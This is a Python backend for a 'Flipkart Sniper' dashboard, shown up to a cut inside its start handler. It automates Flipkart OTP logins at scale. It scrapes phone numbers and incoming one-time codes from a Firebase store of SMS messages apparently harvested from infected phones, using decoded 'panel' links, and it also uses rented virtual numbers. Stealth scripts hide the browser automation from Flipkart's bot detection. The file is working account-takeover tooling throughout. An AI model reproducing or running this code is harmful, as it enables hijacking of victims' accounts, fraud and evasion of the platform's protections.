#!/usr/bin/env python3
"""
Flipkart Sniper Dashboard — Backend Server
FastAPI + Socket.IO + Playwright + MeowSMS / Firebase OTP
"""
import asyncio
import aiohttp
import os
import re
import time
import json
import sys
import csv
import uuid
import psutil
from typing import Optional

from dotenv import load_dotenv
load_dotenv(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), ".env"))

from fastapi import FastAPI, Request
from fastapi.staticfiles import StaticFiles
from fastapi.responses import FileResponse
import socketio
import uvicorn

# ── Windows asyncio fix ───────────────────────────────────────────────────────
if sys.platform == "win32":
    asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())

# ── Paths ─────────────────────────────────────────────────────────────────────
BASE_DIR    = os.path.dirname(os.path.abspath(__file__))
PROJECT_DIR = os.path.dirname(BASE_DIR)
DATA_DIR    = os.path.join(PROJECT_DIR, "data")
CONFIG_FILE = os.path.join(BASE_DIR, "config.json")
USED_FILE   = os.path.join(DATA_DIR, "used.txt")
FAILED_CSV  = os.path.join(DATA_DIR, "failed.csv")

os.makedirs(DATA_DIR, exist_ok=True)

# ── Constants ─────────────────────────────────────────────────────────────────
LOGIN_URL       = "https://www.flipkart.com/account/login"
OTP_WAIT_SEC    = 30        # seconds to wait per attempt
MAX_OTP_RETRIES = 2         # number of resends before giving up
SPEED_DELAY     = {"slow": 3.0, "normal": 1.5, "fast": 0.5}
MEOW_URL        = "https://meowsms.shop/stubs/handler_api.php"

# Playwright selectors for Flipkart login page
# These are SPECIFIC — never include bare input[type="text"] which hits the search bar!
PHONE_SELS = [
    'input[placeholder*="Email/Mobile" i]',      # Flipkart 2024 exact placeholder
    'input[placeholder*="Enter Email" i]',
    'input[placeholder*="mobile number" i]',
    'input[placeholder*="mobile" i]',
    'input[placeholder*="phone" i]',
    'input[placeholder*="email" i]',
    'input[autocomplete="tel"]',
    'input[type="tel"]',
    'input[name*="mobile" i]',
    'input[name*="phone" i]',
]

# Attributes that identify a search bar — used to SKIP these in fallback
SEARCH_BAR_ATTRS = ("q", "search", "query", "keyword")

OTP_SELS = [
    'input[autocomplete="one-time-code"]',
    'input[name*="otp" i]',
    'input[placeholder*="otp" i]',
    'input[inputmode="numeric"]',
    'input[type="number"]',
    'input[placeholder*="OTP" i]',
    'input[maxlength="6"]',           # Flipkart OTP is usually 6-digit
]
OTP_BTN_SELS = [
    'button:has-text("Request OTP")',
    'button:has-text("REQUEST OTP")',
    'button:has-text("GET OTP")',
    'button:has-text("Send OTP")',
    'button:has-text("Continue")',
    'button:has-text("CONTINUE")',
]
RESEND_BTN_SELS = [
    'button:has-text("Resend OTP")',
    'a:has-text("Resend OTP")',
    ':text-is("Resend OTP")',
    ':text("RESEND OTP")',
    ':text("Resend")',
]
SUBMIT_SELS = [
    'button:has-text("Verify")',
    'button:has-text("VERIFY")',
    'button:has-text("Login")',
    'button:has-text("Submit")',
    'button[type="submit"]',
]

# Anti-bot Chromium flags
CHROMIUM_ARGS = [
    "--no-sandbox",
    "--disable-blink-features=AutomationControlled",
    "--disable-dev-shm-usage",
    "--disable-extensions",
    "--no-first-run",
    "--disable-default-apps",
    "--lang=en-IN",
]

# Script injected into every page to hide Playwright fingerprints
STEALTH_SCRIPT = """
Object.defineProperty(navigator, 'webdriver',  { get: () => undefined });
Object.defineProperty(navigator, 'plugins',    { get: () => [1, 2, 3, 4, 5] });
Object.defineProperty(navigator, 'languages',  { get: () => ['en-IN', 'en'] });
window.chrome = { runtime: {} };
"""

# ── Default Config ────────────────────────────────────────────────────────────
DEFAULT_CONFIG = {
    "provider":       "meow",
    "meow_api_key":   os.environ.get("MEOWSMS_API_KEY", ""),
    "meow_service":   "fk",
    "meow_country":   "22",
    "firebase_url":   os.environ.get("FIREBASE_URL", ""),
    "scan_mode":      "deep",
    "tabs":           2,
    "speed":          "normal",
}

# ── State ─────────────────────────────────────────────────────────────────────
class _State:
    def __init__(self):
        self.running        = False
        self.stop_event: Optional[asyncio.Event] = None
        self.orders: dict   = {}          # order_id → order dict
        self.stats          = {"fetched": 0, "numbers": 0, "otp": 0, "login": 0}
        self.used: set      = set()
        self.browsers_open  = 0

state = _State()

# ── Config helpers ────────────────────────────────────────────────────────────
def load_config() -> dict:
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE) as f:
                return {**DEFAULT_CONFIG, **json.load(f)}
        except Exception:
            pass
    return dict(DEFAULT_CONFIG)

def save_config(cfg: dict):
    with open(CONFIG_FILE, "w") as f:
        json.dump(cfg, f, indent=2)

config = load_config()

# ── Used-ID helpers ───────────────────────────────────────────────────────────
def load_used() -> set:
    if os.path.exists(USED_FILE):
        with open(USED_FILE) as f:
            return set(l.strip() for l in f if l.strip())
    return set()

def mark_used(identifier: str):
    state.used.add(identifier)
    with open(USED_FILE, "a") as f:
        f.write(identifier + "\n")

def init_failed_csv():
    if not os.path.exists(FAILED_CSV):
        with open(FAILED_CSV, "w", newline="") as f:
            csv.writer(f).writerow(["timestamp", "phone", "device_id", "firebase_url", "reason"])

def record_failed(phone: str, device_id: str, fb_url: str, reason: str):
    init_failed_csv()
    with open(FAILED_CSV, "a", newline="") as f:
        csv.writer(f).writerow([
            time.strftime("%Y-%m-%d %H:%M:%S"), phone, device_id, fb_url, reason
        ])

# ── FastAPI + Socket.IO ───────────────────────────────────────────────────────
sio     = socketio.AsyncServer(async_mode="asgi", cors_allowed_origins="*")
app     = FastAPI()
sio_app = socketio.ASGIApp(sio, other_asgi_app=app)

app.mount(
    "/static",
    StaticFiles(directory=os.path.join(BASE_DIR, "static")),
    name="static",
)

@app.get("/")
async def index():
    return FileResponse(os.path.join(BASE_DIR, "static", "index.html"))

@app.get("/api/config")
async def api_get_config():
    return config

@app.post("/api/config")
async def api_set_config(request: Request):
    global config
    data = await request.json()
    config.update(data)
    save_config(config)
    return {"ok": True}

@app.get("/api/used_count")
async def api_used_count():
    return {"count": len(state.used)}

# ── Emit helpers ──────────────────────────────────────────────────────────────
async def emit_log(msg: str, level: str = "info"):
    await sio.emit("log", {"message": msg, "level": level})

async def emit_order(order: dict):
    # Strip non-serialisable keys before emitting
    safe = {k: v for k, v in order.items() if not k.startswith("_")}
    await sio.emit("order_update", safe)

async def emit_stats():
    await sio.emit("stats_update", {**state.stats, "used_count": len(state.used)})

async def emit_failed_dialog(phone: str, device_id: str, fb_url: str):
    await sio.emit("otp_failed_dialog", {
        "phone": phone, "device_id": device_id, "fb_url": fb_url
    })

# ── Resource monitor ──────────────────────────────────────────────────────────
async def resource_monitor():
    while True:
        try:
            cpu = psutil.cpu_percent(interval=None)
            ram = psutil.virtual_memory().percent
            await sio.emit("resources", {
                "cpu": round(cpu, 1),
                "ram": round(ram, 1),
                "browsers": state.browsers_open,
            })
        except Exception:
            pass
        await asyncio.sleep(2)

# ── MeowSMS API ───────────────────────────────────────────────────────────────
async def meow_get_number(session: aiohttp.ClientSession) -> Optional[tuple]:
    """Returns (order_id, phone) or None."""
    try:
        async with session.get(MEOW_URL, params={
            "api_key": config["meow_api_key"],
            "action":  "getNumber",
            "service": config.get("meow_service", "fk"),
            "country": config.get("meow_country", "22"),
        }, timeout=aiohttp.ClientTimeout(total=15)) as r:
            text = (await r.text()).strip()
            if text.startswith("ACCESS_NUMBER:"):
                parts = text.split(":")
                if len(parts) >= 3:
                    return parts[1], parts[2]
            await emit_log(f"MeowSMS getNumber → {text}", "warn")
    except Exception as e:
        await emit_log(f"MeowSMS error: {e}", "error")
    return None

async def meow_get_otp(session: aiohttp.ClientSession, order_id: str) -> Optional[str]:
    """Returns 6-digit OTP or None."""
    try:
        async with session.get(MEOW_URL, params={
            "api_key": config["meow_api_key"],
            "action": "getStatus",
            "id": order_id,
        }, timeout=aiohttp.ClientTimeout(total=10)) as r:
            text = (await r.text()).strip()
            if text.startswith("STATUS_OK:"):
                m = re.search(r'\b(\d{4,8})\b', text)
                if m:
                    return m.group(1)
    except Exception:
        pass
    return None

async def meow_cancel(session: aiohttp.ClientSession, order_id: str):
    try:
        async with session.get(MEOW_URL, params={
            "api_key": config["meow_api_key"],
            "action": "setStatus", "id": order_id, "status": "8"
        }, timeout=aiohttp.ClientTimeout(total=10)):
            pass
    except Exception:
        pass

async def meow_confirm(session: aiohttp.ClientSession, order_id: str):
    try:
        async with session.get(MEOW_URL, params={
            "api_key": config["meow_api_key"],
            "action": "setStatus", "id": order_id, "status": "6"
        }, timeout=aiohttp.ClientTimeout(total=10)):
            pass
    except Exception:
        pass

async def meow_balance(session: aiohttp.ClientSession) -> str:
    try:
        async with session.get(MEOW_URL, params={
            "api_key": config["meow_api_key"],
            "action": "getBalance",
        }, timeout=aiohttp.ClientTimeout(total=10)) as r:
            text = (await r.text()).strip()
            if text.startswith("ACCESS_BALANCE:"):
                return text.split(":")[1]
    except Exception:
        pass
    return "?"

# ── Firebase helpers ──────────────────────────────────────────────────────────
def clean_fb_url(url: str) -> str:
    import base64
    from urllib.parse import urlparse, parse_qs
    url = url.strip().rstrip("/")
    # Decode badxweb / profex panel obfuscated links
    if "?s=" in url:
        try:
            parsed = urlparse(url)
            s = parse_qs(parsed.query).get("s", [None])[0]
            if s:
                s += "=" * ((4 - len(s) % 4) % 4)
                decoded = base64.b64decode(s).decode("utf-8")
                if "|||" in decoded:
                    return decoded.split("|||")[0].strip().rstrip("/")
                if decoded.startswith("http"):
                    return decoded.strip().rstrip("/")
        except Exception:
            pass
    return url

def extract_phone(text: str) -> Optional[str]:
    m = re.search(r'(?<!\d)([6-9]\d{9})(?!\d)', text)
    return m.group(1) if m else None

def normalize_digits(text: str) -> str:
    # Normalise unicode digit variants to ASCII
    result = []
    for ch in text:
        cp = ord(ch)
        for base in [0xFF10, 0x0660, 0x06F0, 0x0966, 0x09E6, 0x0A66,
                     0x0AE6, 0x0B66, 0x0BE6, 0x0C66, 0x0CE6, 0x0D66]:
            if base <= cp < base + 10:
                result.append(chr(0x30 + cp - base))
                break
        else:
            result.append(ch)
    return "".join(result)

def extract_otp(text: str) -> Optional[str]:
    norm = normalize_digits(text)
    # Prefer exactly 6 digits
    m6 = re.search(r'(?<!\d)(\d{6})(?!\d)', norm)
    if m6:
        return m6.group(1)
    # Fallback: 4–8 digits
    m = re.search(r'(?<!\d)(\d{4,8})(?!\d)', norm)
    return m.group(1) if m else None

async def firebase_fetch_mapping(session: aiohttp.ClientSession) -> dict:
    """
    Returns device_id → {"phone": ..., "url": ...}
    Supports three scan modes: normal / deep / deepest
    """
    fb_url    = clean_fb_url(config.get("firebase_url", ""))
    scan_mode = config.get("scan_mode", "deep")

    if not fb_url or "firebaseio.com" not in fb_url:
        await emit_log("No valid Firebase URL configured. Go to ⚙️ Settings.", "error")
        return {}

    await emit_log(f"Scanning Firebase [{scan_mode.upper()}]...", "info")

    mapping = {}
    cutoff_days = {"normal": 0, "deep": 5, "deepest": 20}.get(scan_mode, 5)
    cutoff_ms   = int((time.time() - cutoff_days * 86400) * 1000) if cutoff_days else 0

    sem = asyncio.Semaphore(20)

    try:
        # ─ Get all device IDs (shallow) ───────────────────────────────────────
        async with session.get(f"{fb_url}/messages.json?shallow=true",
                               timeout=aiohttp.ClientTimeout(total=30)) as r:
            if r.status != 200:
                await emit_log(f"Firebase HTTP {r.status}", "error")
                return {}
            shallow = await r.json()

        if not shallow or not isinstance(shallow, dict):
            await emit_log("Firebase returned no devices.", "warn")
            return {}

        all_ids = list(shallow.keys())
        await emit_log(f"Found {len(all_ids)} total devices in Firebase.", "info")

        # ─ Online status ──────────────────────────────────────────────────────
        online_ids: set = set()
        try:
            async with session.get(f"{fb_url}/clients.json",
                                   timeout=aiohttp.ClientTimeout(total=20)) as r2:
                if r2.status == 200:
                    clients = await r2.json()
                    if isinstance(clients, dict):
                        online_ids = {did for did, info in clients.items()
                                      if isinstance(info, dict) and info.get("status") is True}
        except Exception:
            pass

        # ─ For "normal" scan, only include online devices ─────────────────────
        if scan_mode == "normal":
            target_ids = list(online_ids)
        elif scan_mode in ("deep", "deepest"):
            # Check which offline devices had activity in cutoff window
            async def is_alive(did):
                async with sem:
                    try:
                        async with session.get(
                            f"{fb_url}/messages/{did}.json?shallow=true",
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as r3:
                            if r3.status == 200:
                                keys = await r3.json()
                                if isinstance(keys, dict):
                                    latest = max(
                                        (int(k) for k in keys if str(k).isdigit()), default=0
                                    )
                                    return did if latest >= cutoff_ms else None
                    except Exception:
                        pass
                    return None

            offline_ids = [d for d in all_ids if d not in online_ids]
            results     = await asyncio.gather(*[is_alive(d) for d in offline_ids])
            alive_ids   = {d for d in results if d}
            target_ids  = list(online_ids | alive_ids)
        else:
            target_ids = all_ids

        await emit_log(f"Targeting {len(target_ids)} active devices.", "info")

        # ─ Fetch last 20 messages per device and extract phone ────────────────
        async def fetch_device(did):
            async with sem:
                try:
                    url = f'{fb_url}/messages/{did}.json?orderBy="$key"&limitToLast=20'
                    async with session.get(url, timeout=aiohttp.ClientTimeout(total=15)) as r4:
                        if r4.status != 200:
                            return
                        msgs = await r4.json()
                        if not isinstance(msgs, dict):
                            return
                        for key, msg_data in sorted(msgs.items(), key=lambda x: x[0], reverse=True):
                            if not isinstance(msg_data, dict):
                                continue
                            text = ""
                            for field in ("message", "body", "text", "content", "smsBody"):
                                val = msg_data.get(field, "")
                                if val and isinstance(val, str):
                                    text = val
                                    break
                            if not text:
                                text = str(msg_data)
                            phone = extract_phone(text)
                            if phone:
                                mapping[did] = {"phone": phone, "url": fb_url}
                                return
                except Exception:
                    pass

        await asyncio.gather(*[fetch_device(d) for d in target_ids])

    except Exception as e:
        await emit_log(f"Firebase scan error: {e}", "error")
        return {}

    await emit_log(f"Firebase scan done — {len(mapping)} numbers found.", "success")
    return mapping

async def firebase_poll_otp(
    session:   aiohttp.ClientSession,
    fb_url:    str,
    device_id: str,
    timeout:   int = OTP_WAIT_SEC,
) -> Optional[str]:
    """
    Poll Firebase for a NEW message containing an OTP for `device_id`.
    Returns the OTP string, or None if timed out.
    """
    deadline = asyncio.get_event_loop().time() + timeout
    known_keys: set = set()

    # Snapshot existing keys so we only pick up NEW messages
    try:
        async with session.get(
            f"{fb_url}/messages/{device_id}.json?shallow=true",
            timeout=aiohttp.ClientTimeout(total=10)
        ) as r:
            if r.status == 200:
                existing = await r.json()
                if isinstance(existing, dict):
                    known_keys = set(existing.keys())
    except Exception:
        pass

    poll_interval = 2.5

    while asyncio.get_event_loop().time() < deadline:
        await asyncio.sleep(poll_interval)
        try:
            async with session.get(
                f"{fb_url}/messages/{device_id}.json?shallow=true",
                timeout=aiohttp.ClientTimeout(total=10)
            ) as r:
                if r.status != 200:
                    continue
                keys_data = await r.json()
                if not isinstance(keys_data, dict):
                    continue

            new_keys = [k for k in keys_data if k not in known_keys]
            if not new_keys:
                continue

            # Fetch new message payloads
            async def fetch_msg(key):
                try:
                    async with session.get(
                        f"{fb_url}/messages/{device_id}/{key}.json",
                        timeout=aiohttp.ClientTimeout(total=10)
                    ) as r2:
                        if r2.status == 200:
                            return key, await r2.json()
                except Exception:
                    pass
                return key, None

            results = await asyncio.gather(*[fetch_msg(k) for k in new_keys])
            for key, msg_data in results:
                known_keys.add(key)
                if not isinstance(msg_data, dict):
                    continue
                text = ""
                for field in ("message", "body", "text", "content", "smsBody"):
                    val = msg_data.get(field, "")
                    if val and isinstance(val, str):
                        text = val
                        break
                if not text:
                    text = str(msg_data)

                otp = extract_otp(normalize_digits(text))
                if otp:
                    return otp

        except Exception:
            pass

    return None

# ── Playwright helpers ────────────────────────────────────────────────────────
async def pw_click(page, selectors: list, timeout: int = 5000) -> bool:
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if await loc.count() > 0:
                await loc.click(timeout=timeout)
                return True
        except Exception:
            pass
    return False

async def pw_fill(page, selectors: list, value: str, timeout: int = 5000) -> bool:
    """Fill a text input. Waits for any input to appear first, verifies value was set."""
    # Wait up to 8s for any input to exist on the page
    try:
        await page.wait_for_selector("input", timeout=8000)
    except Exception:
        pass

    for sel in selectors:
        try:
            loc = page.locator(sel).first
            cnt = await loc.count()
            if cnt == 0:
                continue
            if not await loc.is_visible():
                continue
            await loc.scroll_into_view_if_needed()
            await loc.click(timeout=timeout)
            await asyncio.sleep(0.2)
            await loc.fill("")          # clear first
            await loc.type(value, delay=40)  # type slowly, looks human
            await asyncio.sleep(0.2)
            filled = await loc.input_value()
            if filled:
                return True
        except Exception:
            pass
    return False

async def pw_fill_phone_fallback(page, phone: str) -> bool:
    """
    Last-resort: iterate every visible input EXCEPT search bars.
    Fills the first eligible input that accepts the phone number.
    """
    try:
        inputs = page.locator("input")
        count = await inputs.count()
        for i in range(count):
            inp = inputs.nth(i)
            try:
                if not await inp.is_visible():
                    continue
                itype = (await inp.get_attribute("type") or "text").lower()
                # Skip non-text and submit-style inputs
                if itype in ("hidden", "checkbox", "radio", "submit", "button", "file", "search"):
                    continue
                # Skip search bars by name / placeholder / aria-label
                name        = (await inp.get_attribute("name")        or "").lower()
                placeholder = (await inp.get_attribute("placeholder") or "").lower()
                aria_label  = (await inp.get_attribute("aria-label")  or "").lower()
                combined    = name + placeholder + aria_label
                if any(s in combined for s in SEARCH_BAR_ATTRS):
                    continue
                # Skip Flipkart's global search bar by class hint
                cls = (await inp.get_attribute("class") or "").lower()
                if "search" in cls:
                    continue
                await inp.scroll_into_view_if_needed()
                await inp.click(timeout=3000)
                await asyncio.sleep(0.2)
                await inp.fill("")
                await inp.type(phone, delay=40)
                await asyncio.sleep(0.2)
                val = await inp.input_value()
                if val:
                    return True
            except Exception:
                pass
    except Exception:
        pass
    return False

# ── Core Flipkart login automation ───────────────────────────────────────────
async def automate_flipkart_login(
    browser,
    order_id:  str,
    phone:     str,
    otp_getter,          # async (attempt: int) -> Optional[str]
    delay:     float,
    device_id: str = "",
    fb_url:    str  = "",
):
    """
    Opens a Chromium context, navigates Flipkart login, handles OTP retries.
    NEVER closes the page (requirement #1).
    """
    # ── Stealth context ────────────────────────────────────────────────────────
    context = await browser.new_context(
        user_agent=(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/120.0.0.0 Safari/537.36"
        ),
        extra_http_headers={"Accept-Language": "en-IN,en;q=0.9,hi;q=0.8"},
        viewport={"width": 1280, "height": 800},
    )
    # Hide webdriver fingerprint from Flipkart's bot detection
    await context.add_init_script(STEALTH_SCRIPT)

    page = await context.new_page()
    state.browsers_open += 1

    order = {
        "id":        order_id,
        "phone":     phone,
        "device_id": device_id,
        "fb_url":    fb_url,
        "status":    "opening",
        "otp":       None,
        "attempts":  0,
        "error":     "",
    }
    state.orders[order_id] = order
    await emit_order(order)

    try:
        await emit_log(f"[{phone}] Opening Flipkart...", "info")

        # ── Step 1: Load the login page ────────────────────────────────────────
        # Use "load" (not networkidle) — Flipkart's networkidle can stall forever
        try:
            await page.goto(LOGIN_URL, wait_until="load", timeout=30_000)
        except Exception:
            try:
                await page.goto(LOGIN_URL, wait_until="domcontentloaded", timeout=20_000)
            except Exception as e:
                raise RuntimeError(f"Page load failed: {e}")

        await asyncio.sleep(max(delay, 2.0))   # give JS time to render the login form

        # ── Step 2: Trigger the login form if it hasn't appeared ───────────────
        # Flipkart's /account/login renders the homepage; the actual login FORM
        # is a floating panel that appears after clicking the "Login" nav link.
        # We wait up to 8 seconds for a phone input to appear — if it doesn't,
        # we click the Login button in the header to force the form open.

        LOGIN_FORM_READY_SELS = (
            'input[placeholder*="Email/Mobile" i]',
            'input[placeholder*="mobile" i]',
            'input[placeholder*="email" i]',
            'input[placeholder*="phone" i]',
            'input[type="tel"]',
            'input[autocomplete="tel"]',
        )

        form_appeared = False
        for sel in LOGIN_FORM_READY_SELS:
            try:
                await page.wait_for_selector(sel, timeout=2000)
                form_appeared = True
                break
            except Exception:
                pass

        if not form_appeared:
            await emit_log(f"[{phone}] Login form not visible — clicking Login button...", "warn")
            # Click the Login button / link in the Flipkart header
            for login_trigger in [
                'a:has-text("Login")',
                'button:has-text("Login")',
                'span:has-text("Login")',
                'a[href*="login" i]',
            ]:
                try:
                    loc = page.locator(login_trigger).first
                    if await loc.count() > 0 and await loc.is_visible():
                        await loc.click(timeout=3000)
                        break
                except Exception:
                    pass

            # Wait again for the form to appear after the click
            for sel in LOGIN_FORM_READY_SELS:
                try:
                    await page.wait_for_selector(sel, timeout=6000)
                    form_appeared = True
                    break
                except Exception:
                    pass

        if not form_appeared:
            # Take a debug screenshot so the user can inspect what Playwright sees
            try:
                ss_path = os.path.join(DATA_DIR, f"debug_{phone}.png")
                await page.screenshot(path=ss_path)
                await emit_log(
                    f"[{phone}] Screenshot saved → data/debug_{phone}.png", "warn"
                )
            except Exception:
                pass
            await emit_log(
                f"[{phone}] Login form did not appear — check data/debug_{phone}.png",
                "error"
            )
            order.update(status="failed", error="Login form not found")
            await emit_order(order)
            return

        # ── Step 3: Enter phone number ─────────────────────────────────────────
        order["status"] = "entering_phone"
        await emit_order(order)

        phone_filled = await pw_fill(page, PHONE_SELS, phone)

        if not phone_filled:
            # Last-resort fallback — skips search bars
            await emit_log(f"[{phone}] Using fallback input scan...", "warn")
            phone_filled = await pw_fill_phone_fallback(page, phone)

        if not phone_filled:
            try:
                ss_path = os.path.join(DATA_DIR, f"debug_{phone}.png")
                await page.screenshot(path=ss_path)
                await emit_log(f"[{phone}] Screenshot → data/debug_{phone}.png", "warn")
            except Exception:
                pass
            await emit_log(f"[{phone}] Could not fill phone number", "error")
            order.update(status="failed", error="Phone input not found")
            await emit_order(order)
            return

        await asyncio.sleep(delay * 0.5)

        # ── Step 4: Click "Request OTP" ────────────────────────────────────────
        otp_btn_clicked = await pw_click(page, OTP_BTN_SELS)
        if not otp_btn_clicked:
            # Pressing Enter also submits the phone form on Flipkart
            try:
                await page.keyboard.press("Enter")
                otp_btn_clicked = True
                await emit_log(f"[{phone}] Pressed Enter to request OTP", "info")
            except Exception:
                pass

        if not otp_btn_clicked:
            await emit_log(f"[{phone}] OTP button not found", "error")
            order.update(status="failed", error="OTP button not found")
            await emit_order(order)
            return

        await asyncio.sleep(delay)
        state.stats["numbers"] += 1
        await emit_stats()

        # ─ OTP retry loop ─────────────────────────────────────────────────────
        otp_code = None
        total_attempts = MAX_OTP_RETRIES + 1   # initial + 2 resends

        for attempt in range(total_attempts):
            order["attempts"] = attempt
            order["status"]   = "waiting_otp"
            await emit_order(order)

            if attempt == 0:
                await emit_log(
                    f"[{phone}] Waiting for OTP (attempt 1/{total_attempts}, {OTP_WAIT_SEC}s)...",
                    "info"
                )
            else:
                await emit_log(
                    f"[{phone}] Resending OTP (attempt {attempt + 1}/{total_attempts})...",
                    "warn"
                )
                # Click "Resend OTP" on Flipkart
                resent = await pw_click(page, RESEND_BTN_SELS, timeout=4000)
                if not resent:
                    await emit_log(f"[{phone}] Could not find Resend OTP button", "warn")
                await asyncio.sleep(delay)

            otp_code = await otp_getter(attempt)
            if otp_code:
                break

            await emit_log(
                f"[{phone}] No OTP received in {OTP_WAIT_SEC}s "
                f"(attempt {attempt + 1}/{total_attempts})",
                "warn"
            )

        # ─ OTP completely failed ──────────────────────────────────────────────
        if not otp_code:
            await emit_log(
                f"[{phone}] ❌ OTP failed after {total_attempts} attempts!", "error"
            )
            order.update(status="otp_failed", error="OTP not received")
            await emit_order(order)
            record_failed(phone, device_id or order_id, fb_url, "OTP timeout")
            await emit_failed_dialog(phone, device_id or order_id, fb_url)
            # Page stays open (requirement #1)
            return

        # ─ Enter OTP ──────────────────────────────────────────────────────────
        state.stats["otp"] += 1
        await emit_stats()
        await emit_log(f"[{phone}] ✅ OTP received: {otp_code}", "success")

        order["otp"]    = otp_code
        order["status"] = "entering_otp"
        await emit_order(order)

        await asyncio.sleep(delay * 0.5)

        # Try filling all OTP inputs (single box or 6 separate boxes)
        otp_filled = False
        for sel in OTP_SELS:
            try:
                inputs = page.locator(sel)
                count  = await inputs.count()
                if count == 0:
                    continue
                if count == 1:
                    await inputs.first.fill(otp_code)
                else:
                    for i, digit in enumerate(otp_code[:count]):
                        await inputs.nth(i).fill(digit)
                        await asyncio.sleep(0.05)
                otp_filled = True
                break
            except Exception:
                pass

        if not otp_filled:
            await emit_log(f"[{phone}] Could not fill OTP field", "error")
            order.update(status="failed", error="OTP field not found")
            await emit_order(order)
            return

        await asyncio.sleep(delay * 0.5)

        # ─ Submit ─────────────────────────────────────────────────────────────
        await pw_click(page, SUBMIT_SELS)
        await asyncio.sleep(2.0)

        # ─ Verify login ───────────────────────────────────────────────────────
        logged_in = False
        try:
            await page.wait_for_url(
                lambda u: "account/login" not in u and "login" not in u,
                timeout=8000
            )
            logged_in = True
        except Exception:
            # Check URL manually
            if "account/login" not in page.url:
                logged_in = True

        if logged_in:
            order["status"] = "logged_in"
            state.stats["login"] += 1
            await emit_stats()
            await emit_log(f"[{phone}] 🎉 Logged in successfully!", "success")
            # Save to used.txt — prevents re-login
            identifier = device_id if device_id else phone
            mark_used(identifier)
        else:
            # Submitted — can't confirm without redirect; mark as submitted
            order["status"] = "submitted"
            state.stats["login"] += 1
            await emit_stats()
            await emit_log(f"[{phone}] Login submitted — verify in browser tab.", "info")
            identifier = device_id if device_id else phone
            mark_used(identifier)

        await emit_order(order)
        # Page and context STAY OPEN (requirement #1)

    except asyncio.CancelledError:
        order.update(status="stopped", error="Stopped by user")
        await emit_order(order)
    except Exception as e:
        err_msg = str(e)[:120]
        await emit_log(f"[{phone}] Error: {err_msg}", "error")
        order.update(status="failed", error=err_msg)
        await emit_order(order)
    finally:
        state.browsers_open = max(0, state.browsers_open - 1)
        # DO NOT close context/page — tabs must remain open (requirement #1)

# ── MeowSMS batch runner ──────────────────────────────────────────────────────
async def run_meow_batch(tabs: int, speed: str):
    delay = SPEED_DELAY.get(speed, 1.5)
    state.running = True

    async with aiohttp.ClientSession() as session:
        from playwright.async_api import async_playwright
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=False, args=CHROMIUM_ARGS)
            try:
                tasks = []
                for i in range(tabs):
                    if state.stop_event and state.stop_event.is_set():
                        break

                    await asyncio.sleep(delay * 0.4)   # stagger launches

                    result = await meow_get_number(session)
                    if not result:
                        await emit_log(f"Tab {i+1}: could not get number from MeowSMS", "error")
                        continue

                    order_id, phone = result

                    if phone in state.used:
                        await emit_log(f"Skipping {phone} (already in used.txt)", "warn")
                        await meow_cancel(session, order_id)
                        continue

                    state.stats["fetched"] += 1
                    await emit_stats()
                    await emit_log(f"Got number: +91 {phone} (order {order_id})", "info")

                    # Capture order_id in closure
                    _oid = order_id
                    _session = session

                    async def make_meow_getter(oid, sess):
                        async def getter(attempt: int) -> Optional[str]:
                            deadline = time.time() + OTP_WAIT_SEC
                            while time.time() < deadline:
                                if state.stop_event and state.stop_event.is_set():
                                    return None
                                otp = await meow_get_otp(sess, oid)
                                if otp:
                                    await meow_confirm(sess, oid)
                                    return otp
                                await asyncio.sleep(3)
                            return None
                        return getter

                    getter = await make_meow_getter(_oid, _session)

                    task = asyncio.create_task(
                        automate_flipkart_login(
                            browser, order_id, phone, getter, delay
                        )
                    )
                    tasks.append(task)

                if tasks:
                    await asyncio.gather(*tasks, return_exceptions=True)

            finally:
                await emit_log("Batch complete. Click START for next batch.", "success")
                await sio.emit("batch_done", {})
                state.running = False

# ── Firebase batch runner ─────────────────────────────────────────────────────
async def run_firebase_batch(tabs: int, speed: str):
    delay = SPEED_DELAY.get(speed, 1.5)
    state.running = True

    async with aiohttp.ClientSession() as session:
        mapping = await firebase_fetch_mapping(session)
        if not mapping:
            state.running = False
            await sio.emit("batch_done", {})
            return

        available = [did for did in mapping if did not in state.used]
        await emit_log(f"Available: {len(available)} / {len(mapping)} (filtered used)", "info")

        if not available:
            await emit_log("All devices already used! Check data/used.txt", "warn")
            state.running = False
            await sio.emit("batch_done", {})
            return

        state.stats["fetched"] = len(available)
        await emit_stats()

        from playwright.async_api import async_playwright
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=False, args=CHROMIUM_ARGS)
            try:
                batch  = available[:tabs]
                fb_url = clean_fb_url(config.get("firebase_url", ""))
                tasks  = []

                for i, device_id in enumerate(batch):
                    if state.stop_event and state.stop_event.is_set():
                        break

                    await asyncio.sleep(delay * 0.4)

                    info     = mapping[device_id]
                    phone    = info["phone"]
                    order_id = f"fb_{device_id[:8]}_{uuid.uuid4().hex[:4]}"

                    await emit_log(
                        f"Firebase device {device_id[:12]}... → +91 {phone}", "info"
                    )

                    _did  = device_id
                    _furl = fb_url

                    async def make_fb_getter(did, furl):
                        async def getter(attempt: int) -> Optional[str]:
                            return await firebase_poll_otp(session, furl, did, OTP_WAIT_SEC)
                        return getter

                    getter = await make_fb_getter(_did, _furl)

                    task = asyncio.create_task(
                        automate_flipkart_login(
                            browser, order_id, phone, getter, delay,
                            device_id=device_id, fb_url=fb_url
                        )
                    )
                    tasks.append(task)

                if tasks:
                    await asyncio.gather(*tasks, return_exceptions=True)

            finally:
                await emit_log("Batch complete. Click START for next batch.", "success")
                await sio.emit("batch_done", {})
                state.running = False

# ── Socket.IO event handlers ──────────────────────────────────────────────────
@sio.on("connect")
async def on_connect(sid, environ):
    state.used = load_used()
    await sio.emit("config",      config,                       to=sid)
    await sio.emit("stats_update",{**state.stats, "used_count": len(state.used)}, to=sid)
    await sio.emit("running_state", {"running": state.running}, to=sid)
    await emit_log("Dashboard connected ✓", "success")

@sio.on("start")
async def on_start(sid, data=None):
    if state.running:
        await emit_log("Already running! Wait for current batch to finish.", "warn")
        return

    state.stop_event = asyncio.Event()
    tabs     = int(config.get("tabs",  2))
    speed    = config.get("speed", "normal")
    provider = config.get("provider", "meow")

    # Reset per-batch stats
